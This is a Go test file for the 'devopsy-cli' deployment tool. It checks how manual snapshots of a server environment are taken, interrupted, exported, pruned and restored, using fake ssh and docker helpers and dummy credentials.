package main

import (
	"archive/tar"
	"bytes"
	"context"
	"crypto/rand"
	"errors"
	"io"
	"maps"
	"os"
	"os/exec"
	"path/filepath"
	"regexp"
	"runtime"
	"slices"
	"strconv"
	"strings"
	"syscall"
	"testing"
	"time"

	"github.com/hanoii/devopsy-cli/internal/activity"
	"github.com/hanoii/devopsy-cli/internal/cli"
	"github.com/hanoii/devopsy-cli/internal/images"
	"github.com/hanoii/devopsy-cli/internal/layout"
	"github.com/hanoii/devopsy-cli/internal/remote"
	"github.com/hanoii/devopsy-cli/internal/report"
	"github.com/hanoii/devopsy-cli/internal/testfile"
)

// tarNames are the member names of the tar at path.
func tarNames(t *testing.T, path string) []string {
	t.Helper()
	data, err := os.ReadFile(path)
	if err != nil {
		t.Fatal(err)
	}
	var names []string
	for tr := tar.NewReader(bytes.NewReader(data)); ; {
		h, err := tr.Next()
		if err == io.EOF {
			return names
		}
		if err != nil {
			t.Fatalf("%s: %v", path, err)
		}
		names = append(names, strings.TrimSuffix(h.Name, "/"))
	}
}

var snapshotID = regexp.MustCompile(`taking snapshot ([0-9]{14}) of ([0-9]{14})`)

// A manual take: a first pass into the mirror while everything runs,
// then every service with data and its dependents stopped, the mirror
// brought in line, the services started again, and the tars from the
// mirror afterwards; the snapshot holds the release's code and listing,
// never its tools (images.ToolsFile: a snapshot bookmarks its listing
// alone) nor its session tokens (remote.ProofsFile, the session user's
// alone, beside the log they prove), neither in its export, a manifest and
// the environment's variables; its stop lines go once the services are
// back; keep counts manual snapshots; manual: false and a marked
// environment refuse.
func TestSnapshotTake(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.mirrored("prod")
	s.releaseProd(nil)
	write(t, filepath.Join(s.root, "shop", "prod", "shared", ".env"), "DB_PASSWORD=secret\n", 0o600)
	cur, err := os.Readlink(filepath.Join(s.root, "shop", "prod", "current"))
	if err != nil {
		t.Fatal(err)
	}
	write(t, filepath.Join(s.root, "shop", "prod", filepath.Dir(cur), images.ToolsFile), "jq:1.8\tsha256:j1\tjq\tpulled\n", 0o644)
	// The release's server log has its tokens beside it, which a session following its output
	// past the switch keeps; with no GNU tail (macOS's) none follows, and one is put.
	if proofs := filepath.Join(s.root, "shop", "prod", filepath.Dir(cur), remote.ProofsFile); strings.TrimSpace(readString(proofs)) == "" {
		write(t, proofs, proofToken+"\n", 0o600)
	}

	out, code := s.run(nil, "@prod", "--snapshot")
	docker, _ := s.logs()
	m := snapshotID.FindStringSubmatch(out)
	if code != 0 || m == nil || !strings.Contains(out, "snapshot "+m[1]+" taken") {
		t.Fatalf("take (%d):\n%s\n%s", code, out, docker)
	}
	id, rel := m[1], m[2]
	snap := filepath.Join(s.root, "shop", "prod", "snapshots", id)
	for _, f := range []string{"manifest", "devopsy-images", "code/.devopsy/compose.yaml", "devopsy-target.env", "data/shared.env", "data/images"} {
		if !fileExists(filepath.Join(snap, f)) {
			t.Errorf("the snapshot lacks %s", f)
		}
	}
	if fileExists(filepath.Join(snap, images.ToolsFile)) {
		t.Errorf("the snapshot carries its release's %s", images.ToolsFile)
	}
	if tokens := readString(filepath.Join(s.root, "shop", "prod", "releases", rel, remote.ProofsFile)); strings.TrimSpace(tokens) == "" {
		t.Fatalf("the release %s keeps no %s, so the test checks nothing", rel, remote.ProofsFile)
	}
	if kept := readString(filepath.Join(snap, remote.ProofsFile)); kept != "" {
		t.Errorf("the snapshot %s holds its release's %s, %d bytes of session tokens", id, remote.ProofsFile, len(kept))
	}
	exported, errs, code := s.runIO(nil, nil, "@prod", "--snapshots", "export", id)
	if code != 0 {
		t.Fatalf("export (%d):\n%s", code, errs)
	}
	for _, name := range tarNamesOf(t, exported) {
		if filepath.Base(name) == remote.ProofsFile {
			t.Errorf("the export carries %s off the server", name)
		}
	}
	if got := strings.Join(tarNames(t, filepath.Join(snap, "data", "mnt.db.tar.zst")), " "); !strings.Contains(got, "db/ibdata") {
		t.Errorf("db's tar: %s", got)
	}
	if got := strings.Join(tarNames(t, filepath.Join(snap, "data", "mnt.storage.tar.zst")), " "); !strings.Contains(got, "storage/file.txt") {
		t.Errorf("storage's tar: %s", got)
	}
	manifest := readString(filepath.Join(snap, "manifest"))
	if !strings.HasPrefix(manifest, "format\t1\nkind\tmanual\nrelease\t"+rel+"\n") || !strings.Contains(manifest, "service\tdb\tvolumes\tdb\t\n") || !strings.Contains(manifest, "entry\tstorage\tdir\n") {
		t.Errorf("manifest:\n%s", manifest)
	}
	order := []string{"-mirror-", "/src/db/ /dst/db/", "stop db app", "-stopped-", "/src/db/ /dst/db/", "start db app", "-tar "}
	rest := docker
	for _, want := range order {
		i := strings.Index(rest, want)
		if i < 0 {
			t.Fatalf("missing %q in order:\n%s", want, docker)
		}
		rest = rest[i+len(want):]
	}
	if rec := readString(filepath.Join(s.root, "shop", "prod", ".devopsy-sync.services")); strings.Contains(rec, "snapshot ") {
		t.Errorf("snapshot lines left in the record:\n%s", rec)
	}
	// The take's session's log, saved beside its release, names at its anchor the log its tars'
	// part is in, the snapshot log, where a followed output has one (GNU tail).
	if exec.Command("/bin/sh", "-c", "PATH=/usr/bin:/bin tail --version").Run() == nil {
		if session := readString(filepath.Join(s.root, "shop", "prod", "releases", rel, remote.LogFile)); !strings.Contains(session, "("+remote.SnapshotLogFile+"): snapshot."+id+"\n") {
			t.Errorf("the take's anchor names another log than %s:\n%s", remote.SnapshotLogFile, session)
		}
	}

	// keep: 3 by default; a fourth take removes the oldest.
	for range 3 {
		if out, code := s.run(nil, "@prod", "--snapshot"); code != 0 {
			t.Fatalf("take (%d):\n%s", code, out)
		}
	}
	s.logs()
	if ids := manualSnapshots(snapshotPaths{snaps: filepath.Join(s.root, "shop", "prod", "snapshots")}); len(ids) != 3 || ids[0] == id {
		t.Errorf("kept: %v (the first %s)", ids, id)
	}

	// Listed newest first; removed by a unique prefix, with --yes; a word
	// naming none refuses.
	out, code = s.run(nil, "@prod", "--snapshots")
	ids := manualSnapshots(snapshotPaths{snaps: filepath.Join(s.root, "shop", "prod", "snapshots")})
	if code != 0 || !regexp.MustCompile(`^SNAPSHOT +KIND +RELEASE +TAKEN +SIZE\n`+ids[2]+`  manual  `+rel).MatchString(out) || strings.Count(out, " manual ") != 3 {
		t.Errorf("--snapshots (%d):\n%s", code, out)
	}
	if out, code := s.run(nil, "@prod", "--snapshots", "remove", "1999"); code == 0 || !strings.Contains(out, "has no snapshot 1999: nothing removed") {
		t.Errorf("remove a snapshot that is none (%d):\n%s", code, out)
	}
	if out, code := s.run(nil, "@prod", "--snapshots", "remove", ids[0], "--yes"); code != 0 || !strings.Contains(out, "removing snapshot "+ids[0]) || fileExists(filepath.Join(s.root, "shop", "prod", "snapshots", ids[0])) {
		t.Errorf("remove (%d):\n%s", code, out)
	}
	s.logs()

	// A take cut off leaves its .tmp: INCOMPLETE, and IN PROGRESS only
	// while a take holds the snapshot lock, never a removal or a restore,
	// which hold it too (no holding file: snapshotLock removes a take's).
	cut := filepath.Join(s.root, "shop", "prod", "snapshots", remote.NextReleaseID(time.Now(), ids)+".tmp")
	write(t, filepath.Join(cut, remote.SnapshotManifest), "format\t1\nkind\tmanual\n", 0o600)
	lock, err := os.OpenFile(filepath.Join(s.root, "shop", "prod", remote.SnapshotLockFile), os.O_WRONLY|os.O_CREATE, 0o644)
	if err != nil {
		t.Fatal(err)
	}
	if err := syscall.Flock(int(lock.Fd()), syscall.LOCK_EX); err != nil {
		t.Fatal(err)
	}
	out, code = s.run(nil, "@prod", "--snapshots")
	lock.Close()
	os.RemoveAll(cut)
	if code != 0 || !strings.Contains(out, "INCOMPLETE") || strings.Contains(out, "IN PROGRESS") {
		t.Errorf("a cut take's snapshot while another holds the snapshot lock (%d):\n%s", code, out)
	}
	s.logs()

	// Off, and on a marked environment: refused, nothing stopped.
	if out, code := s.run(nil, "@nosnap", "--snapshot"); code == 0 || !strings.Contains(out, "manual snapshots are off for nosnap") {
		t.Errorf("manual: false (%d):\n%s", code, out)
	}
	write(t, filepath.Join(s.root, "shop", "prod", ".devopsy-sync.incomplete"), "2026-10-25 00:00:00\tdb\timport\tcut\n", 0o644)
	out, code = s.run(nil, "@prod", "--snapshot")
	docker, _ = s.logs()
	if code == 0 || !strings.Contains(out, "did not complete") || strings.Contains(docker, " stop ") {
		t.Errorf("a marked environment (%d):\n%s\n%s", code, out, docker)
	}
}

// A Ctrl-C during the stopped pass cancels the take: the services start
// again, their snapshot lines go, and no snapshot is left.
func TestSnapshotInterrupt(t *testing.T) {
	t.Parallel()
	// With a mirror, during its stopped rsync; without one, during the
	// tars it writes while stopped.
	for _, slow := range []string{"FAKE_SLOW_STOPPED", "FAKE_SLOW_TAR"} {
		s := newSyncSetup(t)
		if slow == "FAKE_SLOW_STOPPED" {
			s.mirrored("prod")
		}
		s.releaseProd(nil)
		started := filepath.Join(t.TempDir(), "started")
		outFile, err := os.CreateTemp(t.TempDir(), "out")
		if err != nil {
			t.Fatal(err)
		}
		cmd := exec.Command(binary, "@prod", "--snapshot")
		cmd.Dir = s.project
		cmd.Env = append(append([]string{}, s.env...), slow+"="+started)
		cmd.Stdin = strings.NewReader("")
		cmd.Stdout, cmd.Stderr = outFile, outFile
		if err := cmd.Start(); err != nil {
			t.Fatal(err)
		}
		for start := time.Now(); !fileExists(started); time.Sleep(50 * time.Millisecond) {
			if time.Since(start) > startWait {
				_ = cmd.Process.Kill()
				t.Fatalf("%s: the stopped pass never started:\n%s", slow, readString(outFile.Name()))
			}
		}
		start := time.Now()
		_ = cmd.Process.Signal(syscall.SIGINT)
		_ = cmd.Wait()
		out := readString(outFile.Name())
		if cmd.ProcessState.ExitCode() != 130 || time.Since(start) > 15*time.Second || !strings.Contains(out, "devopsy: warning: interrupted: the server cancels the snapshot of @prod and starts its services again\n") {
			t.Fatalf("%s: interrupt (%d, %s):\n%s", slow, cmd.ProcessState.ExitCode(), time.Since(start), out)
		}
		base := filepath.Join(s.root, "shop", "prod")
		for !strings.Contains(readString(s.log), "start db app") || strings.Contains(readString(filepath.Join(base, ".devopsy-sync.services")), "snapshot ") {
			if time.Since(start) > 15*time.Second {
				t.Fatalf("%s: the services not started again, or their snapshot lines left:\n%s\n%s", slow, readString(s.log), readString(filepath.Join(base, ".devopsy-sync.services")))
			}
			time.Sleep(100 * time.Millisecond)
		}
		if left, _ := filepath.Glob(filepath.Join(base, "snapshots", "2*")); len(left) > 0 {
			t.Errorf("%s: snapshots left: %v", slow, left)
		}
	}
}

// Past its stopped pass a take finishes on its own, whatever happens to its session: with its
// operator killed outright while its tars are made, or its session ended by a second Ctrl-C, the
// snapshot lands all the same, its lines going to its release's snapshot log alone, and --log
// shows that part with its end.
func TestTakeFinishesWithItsSessionGone(t *testing.T) {
	t.Parallel()
	if exec.Command("/bin/sh", "-c", "PATH=/usr/bin:/bin tail --version").Run() != nil {
		t.Skip("no GNU tail: followOutput writes no log")
	}
	for _, how := range []string{"its operator killed", "a second Ctrl-C"} {
		t.Run(how, func(t *testing.T) {
			t.Parallel()
			s := newSyncSetup(t)
			s.mirrored("prod")
			s.releaseProd(nil)
			started := filepath.Join(t.TempDir(), "started")
			t.Cleanup(func() { write(t, started+".go", "", 0o644) })
			take, takeOut := s.start([]string{"FAKE_SLOW_TAR=" + started}, nil, "@prod", "--snapshot")
			waitFile(t, started, "the take's tars", startWait, func() string { return takeOut.String() + readString(s.log) })
			if how == "its operator killed" {
				_ = syscall.Kill(-take.Process.Pid, syscall.SIGKILL)
			} else {
				_ = take.Process.Signal(syscall.SIGINT)
				for start := time.Now(); !strings.Contains(takeOut.String(), "Ctrl-C again ends the session"); time.Sleep(50 * time.Millisecond) {
					if time.Since(start) > startWait {
						t.Fatalf("the first Ctrl-C never said the take goes on:\n%s", takeOut)
					}
				}
				_ = take.Process.Signal(syscall.SIGINT)
			}
			_ = take.Wait()
			m := snapshotID.FindStringSubmatch(takeOut.String())
			if m == nil {
				t.Fatalf("the take named no snapshot:\n%s", takeOut)
			}
			// The session gone, the tars are let go: the take writes them, and ends, on its own.
			write(t, started+".go", "", 0o644)
			s.waitReleaseTars()
			if !fileExists(filepath.Join(s.root, "shop", "prod", "snapshots", m[1], remote.SnapshotManifest)) {
				t.Fatalf("the take did not finish on its own, no snapshot %s; it said:\n%s\ndocker:\n%s", m[1], takeOut, readString(s.log))
			}
			log, code := s.run(nil, "@prod", "--log")
			_, part, shown := strings.Cut(log, remote.SnapshotLogAnchor+"\n")
			if code != 0 || !shown || !strings.Contains(part, "snapshot "+m[1]+" taken") || !strings.Contains(part, "the snapshot's part ended at") || !strings.Contains(part, ", exit 0\n") {
				t.Errorf("--log (%d) does not show how the take ended:\n%s", code, log)
			}
		})
	}
}

// A take whose connection is lost during its stopped pass, its server noticing only once the
// pass ended, is cancelled there, as its operator says ("before the stopped pass ended": the
// snapshot may not be taken): a take goes on past its stopped pass only once its operator
// answered that the pass ended (waitBeat), so an operator who never heard it never says less
// than what happened. Fails without the beat: the take disarmed its watcher on its own and
// landed while its operator said it may not be taken.
func TestTakeLostBeforeItsOperatorHeard(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	out, code := s.run([]string{"FAKE_SSH_CUT_AT=the services stopped"}, "@prod", "--snapshot")
	m := snapshotID.FindStringSubmatch(out)
	if code != sshLost || m == nil || !strings.Contains(out, "before the stopped pass ended") {
		t.Fatalf("a take lost during its stopped pass (%d):\n%s", code, out)
	}
	s.waitReleaseTars()
	if fileExists(filepath.Join(s.root, "shop", "prod", "snapshots", m[1])) {
		t.Errorf("snapshot %s landed, while its operator, who never heard its stopped pass end, said it may not be taken:\n%s", m[1], out)
	}
}

// A take waits for its operator's beat holding the release and sync locks, as every beat's wait
// does: from there to its tars it needs the release it was taken in (its snapshot log, which
// followOutput makes there, and its shell's directory), and a release that went through while
// the operator was silent for less than the quiet time could prune that release (keep: 1), the
// take then ending on the shell's own words. The release waits instead. The real flock (Linux).
func TestTakeWaitingForItsBeatKeepsItsRelease(t *testing.T) {
	t.Parallel()
	flock, err := exec.LookPath("flock")
	if err != nil {
		t.Skip("no flock")
	}
	s := newSyncSetup(t)
	s.envConfig("prod", "{releases: {keep: 1}}")
	s.releaseProd(nil)
	started := filepath.Join(t.TempDir(), "started")
	t.Cleanup(func() { write(t, started+".go", "", 0o644) })
	take, takeOut := s.start([]string{"FAKE_SLOW_TAR=" + started, "FAKE_REAL_FLOCK=" + flock}, nil, "@prod", "--snapshot")
	t.Cleanup(func() { _ = syscall.Kill(-take.Process.Pid, syscall.SIGKILL); _ = take.Wait() })
	waitFile(t, started, "the take's stopped pass", startWait, func() string { return takeOut.String() })
	// The operator frozen during the stopped pass: no beat, no answer, its pipe still open.
	if err := syscall.Kill(take.Process.Pid, syscall.SIGSTOP); err != nil {
		t.Fatal(err)
	}
	write(t, started+".go", "", 0o644)
	base := filepath.Join(s.root, "shop", "prod")
	for start := time.Now(); ; time.Sleep(50 * time.Millisecond) {
		if next, _ := filepath.Glob(filepath.Join(base, ".devopsy-watch.*.next")); len(next) > 0 {
			break
		}
		if time.Since(start) > startWait {
			t.Fatalf("the take never waited for its operator's beat:\n%s", readString(s.log))
		}
	}
	// A release meanwhile, which prunes the release the take was taken in. Waited for well
	// under the watcher's quiet time: one that waits for the take's locks goes on after it.
	release, releaseOut := s.start([]string{"FAKE_REAL_FLOCK=" + flock}, nil, "@prod", "--release")
	released := make(chan struct{})
	go func() { _ = release.Wait(); close(released) }()
	select {
	case <-released:
	case <-time.After(15 * time.Second):
	}
	// The operator back: its next beat reaches the watcher, and the take goes on.
	if err := syscall.Kill(take.Process.Pid, syscall.SIGCONT); err != nil {
		t.Fatal(err)
	}
	_ = take.Wait()
	<-released
	s.waitReleaseTars()
	out := takeOut.String()
	m := snapshotID.FindStringSubmatch(out)
	if m == nil {
		t.Fatalf("the take named no snapshot:\n%s", out)
	}
	if code := take.ProcessState.ExitCode(); code != 0 || !fileExists(filepath.Join(base, "snapshots", m[1])) {
		t.Errorf("a take whose operator answered its beat ended %d, snapshot %s in place: %v, after a release pruned its release while it waited:\n%s\nthe release:\n%s",
			code, m[1], fileExists(filepath.Join(base, "snapshots", m[1])), out, releaseOut)
	}
}

// A take cancelled by a first Ctrl-C while its beat's marker was on its way to the operator is
// never said to go on: the operator answers the marker into a pipe the Ctrl-C closed, the byte
// never goes out, and the watcher takes the pipe's end for a session gone and cancels it (Live
// set only once the byte went out, remote.Call). The same holds for every session that answers
// a beat. Here the marker is held on its way while the Ctrl-C comes.
func TestTakeInterruptedBeforeItsBeatNeverGoesOn(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	tmp := t.TempDir()
	hold := filepath.Join(tmp, "hold")
	t.Cleanup(func() { write(t, hold+".go", "", 0o644) })
	// The fake ssh, a watched session's stderr held at its BeatMarker line until hold.go exists.
	wrapper := filepath.Join(tmp, "holdssh")
	write(t, wrapper, `#!/bin/sh
`+testfile.Waits+`case "$*" in *DEVOPSY_INTERNAL_WATCH=1*) ;; *) exec "$REVIEW_REAL_SSH" "$@" ;; esac
fifo=$REVIEW_HOLD.fifo
mkfifo "$fifo"
exec 3<&0
"$REVIEW_REAL_SSH" "$@" <&3 2>"$fifo" &
pid=$!
exec 3<&-
while IFS= read -r l || [ -n "$l" ]; do
  case $l in *devopsy-internal-beat*) : >"$REVIEW_HOLD"; waitFor "$REVIEW_HOLD.go" 20 ;; esac
  printf '%s\n' "$l" >&2
done <"$fifo"
wait "$pid"
`, 0o755)
	take, takeOut := s.start([]string{"DEVOPSY_SSH_COMMAND=" + wrapper, "REVIEW_REAL_SSH=" + filepath.Join(filepath.Dir(s.log), "bin", "fakessh"), "REVIEW_HOLD=" + hold}, nil, "@prod", "--snapshot")
	t.Cleanup(func() { _ = syscall.Kill(-take.Process.Pid, syscall.SIGKILL); _ = take.Wait() })
	waitFile(t, hold, "the take's beat", startWait, func() string { return takeOut.String() })
	_ = take.Process.Signal(syscall.SIGINT)
	base := filepath.Join(s.root, "shop", "prod")
	for start := time.Now(); ; time.Sleep(50 * time.Millisecond) {
		fired, _ := filepath.Glob(filepath.Join(base, ".devopsy-watch.*.fired"))
		if len(fired) > 0 && strings.Contains(takeOut.String(), "the server cancels the snapshot") {
			break
		}
		if time.Since(start) > startWait {
			t.Fatalf("the Ctrl-C never cancelled the take:\n%s", takeOut)
		}
	}
	write(t, hold+".go", "", 0o644)
	_ = take.Wait()
	out := takeOut.String()
	m := snapshotID.FindStringSubmatch(out)
	if m == nil {
		t.Fatalf("the take named no snapshot:\n%s", out)
	}
	s.waitReleaseTars()
	landed := fileExists(filepath.Join(base, "snapshots", m[1]))
	if !landed && (strings.Contains(out, "goes on by itself") || strings.Contains(out, "and went on")) {
		t.Errorf("snapshot %s cancelled on the server, while its operator said it goes on:\n%s", m[1], out)
	}
}

// A take cancelled at its beat with its session alive (its watcher killed outright, waitBeat
// giving up at its own bound) says so, as a reload's and a --no-code restore's do: it ended past
// its stopped pass, its operator having answered the beat, and would otherwise exit 130 with no
// word. The wait is waitBeat's bound, 20 s here, by design (TestWaitBeatWithoutWatcher).
func TestTakeCancelledAtItsBeatsBoundSaysSo(t *testing.T) {
	t.Parallel()
	if runtime.GOOS != "linux" {
		t.Skip("the watcher is found through /proc")
	}
	s := newSyncSetup(t)
	s.releaseProd(nil)
	started := filepath.Join(t.TempDir(), "started")
	t.Cleanup(func() { write(t, started+".go", "", 0o644) })
	// Held in its stopped pass (no mirror: its tars are written while stopped).
	take, out := s.start([]string{remote.HeartbeatEveryEnv + "=1", "FAKE_SLOW_TAR=" + started}, nil, "@prod", "--snapshot")
	waitFile(t, started, "the take's stopped pass", startWait, func() string { return out.String() + readString(s.log) })
	// Its watcher, killed outright.
	armed := filepath.Join(s.root, "shop", "prod", ".devopsy-watch.")
	killed := 0
	procs, _ := filepath.Glob("/proc/[0-9]*/cmdline")
	for _, f := range procs {
		line, _ := os.ReadFile(f)
		if bytes.Contains(line, []byte(remote.WatchSessionFlag+"\x00")) && bytes.Contains(line, []byte("\x00"+armed)) {
			if pid, err := strconv.Atoi(filepath.Base(filepath.Dir(f))); err == nil && syscall.Kill(pid, syscall.SIGKILL) == nil {
				killed++
			}
		}
	}
	if killed != 1 {
		_ = take.Process.Kill()
		t.Fatalf("%d watchers of the take found and killed, want 1:\n%s", killed, out)
	}
	write(t, started+".go", "", 0o644)
	done := make(chan struct{})
	go func() { _ = take.Wait(); close(done) }()
	select {
	case <-done:
	case <-time.After(startWait):
		_ = take.Process.Kill()
		<-done
		t.Fatalf("the take never ended:\n%s", out)
	}
	if code := take.ProcessState.ExitCode(); code != 1 || !strings.Contains(out.String(), "devopsy: error: the session ended: snapshot ") {
		t.Errorf("a take cancelled by its beat's own bound, its session alive, never interrupted, ended %d (want 1, as a reload's or a restore's), or with no error said:\n%s", code, out)
	}
}

// A take whose session was lost before its operator heard its stopped pass end is cancelled, its
// manifest dropped, and the next take removes what it left rather than finish it: its operator,
// told it may not be taken, who takes it again, never gets both, the first counting toward keep.
func TestTakeCancelledAtItsBeatNeverLands(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	out, code := s.run([]string{"FAKE_SSH_CUT_AT=the services stopped"}, "@prod", "--snapshot")
	m := snapshotID.FindStringSubmatch(out)
	if code != sshLost || m == nil {
		t.Fatalf("a take lost during its stopped pass (%d):\n%s", code, out)
	}
	s.waitReleaseTars()
	again, code := s.run(nil, "@prod", "--snapshot")
	// The next take may get the same id within its second: what counts is one snapshot.
	taken, _ := filepath.Glob(filepath.Join(s.root, "shop", "prod", "snapshots", "[0-9]*"))
	if code != 0 || len(taken) != 1 {
		t.Errorf("snapshot %s, cancelled at its beat, landed or stayed with the next take (%d), snapshots %v:\n%s\nthen:\n%s", m[1], code, taken, out, again)
	}
}

// A restore whose data may not fit where it goes (more to write than the
// free space plus what it replaces, per filesystem) warns before
// anything stops, and goes on: a warning only, sparse files counting
// whole. One with room says nothing.
func TestSnapshotRestoreSpaceWarns(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	out, code := s.run(nil, "@prod", "--snapshot")
	m := snapshotID.FindStringSubmatch(out)
	if code != 0 || m == nil {
		t.Fatalf("take (%d):\n%s", code, out)
	}
	if out, code := s.run(nil, "@prod", "--snapshots", "restore", m[1], "--no-code", "--yes"); code != 0 || strings.Contains(out, "may not fit") {
		t.Errorf("a restore with room (%d):\n%s", code, out)
	}
	s.logs()
	out, code = s.run([]string{"FAKE_FREE_KB=0", "FAKE_DU=0"}, "@prod", "--snapshots", "restore", m[1], "--no-code", "--yes")
	docker, _ := s.logs()
	warned := strings.Index(out, "'s data may not fit on fakefs: ")
	if code != 0 || warned < 0 || !strings.Contains(out, " free with what it replaces (sparse files counted whole)") || !strings.Contains(out, "snapshot "+m[1]+"'s data restored (") {
		t.Errorf("a restore without room (%d):\n%s", code, out)
	}
	if first := strings.Index(out, "restoring mnt/"); !strings.Contains(docker, "-space ") || first < 0 || warned > first {
		t.Errorf("the space not measured before the first write:\n%s\n%s", out, docker)
	}
}

// A full restore: a new release made from the snapshot's copy of its
// release, its tars checked, the data written back between the images
// and the switch (the services stopped, then started by its run step),
// its record naming the snapshot; the release it leaves stays live, a
// rollback target. --with-env brings shared/.env and shared/inherit.env
// back; without it a difference is said, of inherit.env in the keys the
// release takes alone (prod, no child, takes none). The inherit.env it
// brings back, which may come from another server's snapshot, sets only
// what the release takes from a parent: here, as prod has none, nothing.
func TestSnapshotRestore(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	base := filepath.Join(s.root, "shop", "prod")
	write(t, filepath.Join(base, "shared", ".env"), "DB_PASSWORD=old\n", 0o600)
	write(t, filepath.Join(base, "shared", remote.InheritFile), "INHERITED_PW='old'\n", 0o600)
	out, code := s.run(nil, "@prod", "--snapshot")
	m := snapshotID.FindStringSubmatch(out)
	if code != 0 || m == nil {
		t.Fatalf("take (%d):\n%s", code, out)
	}
	id, taken := m[1], m[2]
	write(t, filepath.Join(s.mnt("prod"), "storage", "file.txt"), "changed\n", 0o644)
	write(t, filepath.Join(s.mnt("prod"), "storage", "new.txt"), "new\n", 0o644)
	write(t, filepath.Join(base, "shared", ".env"), "DB_PASSWORD=new\n", 0o600)
	write(t, filepath.Join(base, "shared", remote.InheritFile), "INHERITED_PW='new'\n", 0o600)
	s.logs()

	out, code = s.run(nil, "@prod", "--snapshots", "restore", id, "--yes")
	docker, _ := s.logs()
	r := restoringAs.FindStringSubmatch(out)
	if code != 0 || r == nil || !strings.Contains(out, "deploy in shop-prod") {
		t.Fatalf("restore (%d):\n%s\n%s", code, out, docker)
	}
	if got := readString(filepath.Join(s.mnt("prod"), "storage", "file.txt")); got != "from prod\n" || fileExists(filepath.Join(s.mnt("prod"), "storage", "new.txt")) {
		t.Errorf("storage after the restore: %q, new.txt kept %v", got, fileExists(filepath.Join(s.mnt("prod"), "storage", "new.txt")))
	}
	if s.current("prod") != "releases/"+r[1] || r[1] == taken {
		t.Errorf("current %s, the restore's release %s (the snapshot's %s)", s.current("prod"), r[1], taken)
	}
	if rec := readString(filepath.Join(base, "releases", r[1], "devopsy-release.json")); !strings.Contains(rec, `"restore":"`+id+`"`) {
		t.Errorf("the restore's record: %s", rec)
	}
	if out, code := s.run(nil, "@prod", "--releases"); code != 0 || !strings.Contains(out, ", restore of snapshot "+id) {
		t.Errorf("--releases (%d):\n%s", code, out)
	}
	if fileExists(filepath.Join(base, "releases", taken, "rolled-back")) || fileExists(filepath.Join(base, "releases", taken, "devopsy-rolled-back")) {
		t.Errorf("the release it left marked rolled back")
	}
	// The fake's deploy starts nothing: what the restore stopped, running
	// before it, is started once the run step ended, as a release's
	// snapshot does (startLeftDown), never left down with its record gone.
	if down := strings.Fields(readString(s.log + ".stopped.shop-prod")); len(down) > 0 {
		t.Errorf("%v left stopped after the run step, the record %q:\n%s", down, readString(filepath.Join(base, ".devopsy-sync.services")), out)
	}
	order := []string{"-check ", "stop db app", "-extract-", "deploy"}
	rest := docker + out
	for _, want := range order[:3] {
		i := strings.Index(rest, want)
		if i < 0 {
			t.Fatalf("missing %q in order:\n%s", want, docker)
		}
		rest = rest[i+len(want):]
	}
	if readString(filepath.Join(base, "shared", ".env")) != "DB_PASSWORD=new\n" || !strings.Contains(out, "devopsy: warning: the snapshot's shared/.env differs from the environment's in DB_PASSWORD: kept as it is\n") {
		t.Errorf("shared/.env without --with-env: %q\n%s", readString(filepath.Join(base, "shared", ".env")), out)
	}
	// The way to bring it back, a command that works as copied: devopsy
	// alone, without the address, runs on the local environment.
	if !regexp.MustCompile(`devopsy @\S+ --snapshots restore ` + id + ` --with-env`).MatchString(out) {
		t.Errorf("the --with-env hint names no address:\n%s", out)
	}
	if fileExists(filepath.Join(base, remote.SyncIncompleteFile)) || strings.Contains(readString(filepath.Join(base, ".devopsy-sync.services")), "stop ") {
		t.Errorf("a mark or stop lines left:\n%s", readString(filepath.Join(base, ".devopsy-sync.services")))
	}
	if out, code := s.run(nil, "@prod", "--snapshots", "restore", id, "--with-env", "--yes"); code != 0 || readString(filepath.Join(base, "shared", ".env")) != "DB_PASSWORD=old\n" || readString(filepath.Join(base, "shared", remote.InheritFile)) != "INHERITED_PW='old'\n" {
		t.Errorf("--with-env (%d): %q\n%s", code, readString(filepath.Join(base, "shared", ".env")), out)
	}
	if out, code := s.run(nil, "@prod", "--env"); code != 0 || !strings.Contains(out, "DB_PASSWORD=") || strings.Contains(out, "INHERITED_PW") {
		t.Errorf("--env after --with-env (%d):\n%s", code, out)
	}
	// Its links to shared/ relative again once the snapshot's values are
	// in place, as every release's are.
	for _, name := range []string{".env", remote.InheritFile} {
		code, _ := filepath.EvalSymlinks(filepath.Join(base, "current"))
		dot := filepath.Join(code, ".devopsy")
		if link, err := os.Readlink(filepath.Join(dot, name)); err != nil || filepath.IsAbs(link) || filepath.Clean(filepath.Join(dot, link)) != filepath.Join(base, "shared", name) {
			t.Errorf("after --with-env, .devopsy/%s is %q (%v), want a relative link to shared/%s", name, link, err, name)
		}
	}
	if out, code := s.run(nil, "@prod", "--snapshots", "restore", "1999", "--yes"); code == 0 || !strings.Contains(out, "has no snapshot 1999: nothing restored") {
		t.Errorf("a snapshot that is none (%d):\n%s", code, out)
	}
}

// A child's restore without --with-env says the snapshot's inherit.env differs in a key its
// release takes, before the question: data made under the snapshot's inherited password may
// not work with the one it inherits now. A key it does not take is never named.
func TestSnapshotRestoreSaysInheritedDiffers(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	write(t, filepath.Join(s.dot, "config.yaml"), "project: shop\ndefaults:\n  mode: image\n  release: deploy\nenvironments:\n  prod: {inherit: [PW]}\n  dev: {parent: prod}\n", 0o644)
	s.releaseProd(nil)
	write(t, filepath.Join(s.root, "shop", "prod", "shared", ".env"), "PW=old\n", 0o600)
	if out, code := s.run(nil, "@dev", "--release"); code != 0 {
		t.Fatalf("dev (%d):\n%s", code, out)
	}
	out, code := s.run(nil, "@dev", "--snapshot")
	m := snapshotID.FindStringSubmatch(out)
	if code != 0 || m == nil {
		t.Fatalf("take (%d):\n%s", code, out)
	}
	write(t, filepath.Join(s.root, "shop", "dev", "shared", remote.InheritFile), "PW='new'\nEXTRA='x'\n", 0o600)
	out, _ = s.run(nil, "@dev", "--snapshots", "restore", m[1])
	if !strings.Contains(out, "devopsy: warning: the snapshot's shared/inherit.env differs from the environment's in PW: kept as it is\n") || strings.Contains(out, "EXTRA") {
		t.Errorf("a restore whose inherited password differs:\n%s", out)
	}
}

// A take killed outright leaves its snapshot lines: the next release's
// settle starts those services (nothing else would), unless the
// environment is marked, which keeps them down.
